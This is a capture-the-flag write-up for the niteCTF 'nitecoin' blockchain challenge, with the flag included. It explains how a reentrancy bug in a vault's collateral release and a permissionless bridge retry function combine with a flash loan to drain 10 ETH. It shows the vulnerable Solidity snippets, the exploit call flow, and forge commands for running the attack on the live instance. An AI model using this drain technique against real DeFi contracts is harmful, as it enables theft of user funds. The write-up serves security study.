# nitecoin — niteCTF

**Category:** blockchain / DeFi pwn
**Goal:** `Setup.isSolved()` → `address(vault).balance == 0` (drain the vault's 10 ETH).
**Flag:** `nite{br0_y0u_r0bbed_n0w_m3_1m_s4d}`
**Status:** SOLVED. forge test passes against the real contracts; live instance drained
(`isSolved() == true`, vault balance 0).

## Setup state

```
vault.balance        = 10 ETH   (5 ETH at `new Vault{value:5}` + 5 ETH via lockCollateral)
locked[BORROWER]     = 5 ETH    (only the lockCollateral half is accounted)
pool liquidity       = 50_000 NITE
BORROWER debt        = 10_000 NITE,  collateral 5 ETH
DEX                  = 20_000 NITE / 10 ETH @ 2000 NITE/ETH
```

The vault physically holds **10 ETH** but its ledger only knows about **5**. The target is
to get all 10 out.

## The bugs

**1. Reentrancy — ETH sent before state update (`Vault.releaseCollateral`):**

```solidity
(bool ok,) = liquidator.call{value: amount}("");   // external call FIRST
require(ok, "vault: send failed");
unchecked { locked[borrower] -= amount; }           // decrement AFTER
```

During the `liquidator.call`, `locked[borrower]` is still at its pre-decrement value, so a
re-entrant release passes the same `locked >= amount` check.

**2. Permissionless re-delivery (`Bridge.retryDelivery`):**

```solidity
function retryDelivery() external {                 // anyone can call
    require(pendingLiquidator != address(0), "bridge: nothing pending");
    _deliver();                                     // re-sends `pending`
}
```

`pending` is cleared only *after* a delivery returns `ok`. Inside the first release's
external call, `pending` is still set, so `retryDelivery()` fires the **same** release a
second time.

## The exploit

```
pool.flashLoan(10_000 NITE)                 // zero-capital funding
  onFlashLoan:
    nite.approve(pool, 10_000)
    pool.liquidate(BORROWER)
      -> pool transferFrom(this, pool, 10_000 NITE)   // debt "repaid" (flash returns it)
      -> bridge.sendCollateralRelease(this, BORROWER, 5 ETH)
         pending = (this, BORROWER, 5 ETH); _deliver()
           -> vault.releaseCollateral(this, BORROWER, 5 ETH)   [locked 5 >= 5 ok]
              -> this.receive() gets 5 ETH   (vault 10 -> 5)
                 -> bridge.retryDelivery()               // pending still set!
                    -> vault.releaseCollateral(this, BORROWER, 5 ETH)  [locked STILL 5 >= 5 ok]
                       -> this.receive() gets 5 ETH  (vault 5 -> 0); (retried flag stops recursion)
                       -> locked -= 5  => 0
              -> locked -= 5  => underflow (unchecked, irrelevant)
  // flash loan check: pool NITE balance restored to 50_000 -> passes
isSolved(): vault.balance == 0  ✓
```

Two deliveries of 5 ETH drain the full 10 ETH; the vault only ever had exactly enough for
two. The flash loan makes the whole thing cost nothing but gas.

## Reproduce / verify (local)

```bash
cd exploit
forge install foundry-rs/forge-std
forge test -vvv          # deploys Setup{value:20 ether}, runs Exploit, asserts vault==0
# [PASS] testDrain()  -> vault drained to 0, isSolved() == true
```

## Live run

`.env` holds `RPC_URL`, `PRIVKEY`, `SETUP_CONTRACT_ADDR` (gitignored).

```bash
cd exploit
SETUP=<SETUP_CONTRACT_ADDR> forge script script/Run.s.sol:Run \
  --rpc-url "$RPC_URL" --private-key "$PRIVKEY" --broadcast --slow
# then claim the flag from the challenge launcher once isSolved() == true
```

## Files

- `exploit/Exploit.sol` — the `IFlashLoanReceiver` + reentrant `receive()` drain.
- `exploit/test/Exploit.t.sol` — forge test asserting the vault is emptied.
- `exploit/script/Run.s.sol` — live deploy+run.
- `exploit/*.sol` — handout contracts (flat layout, compiles as-is).
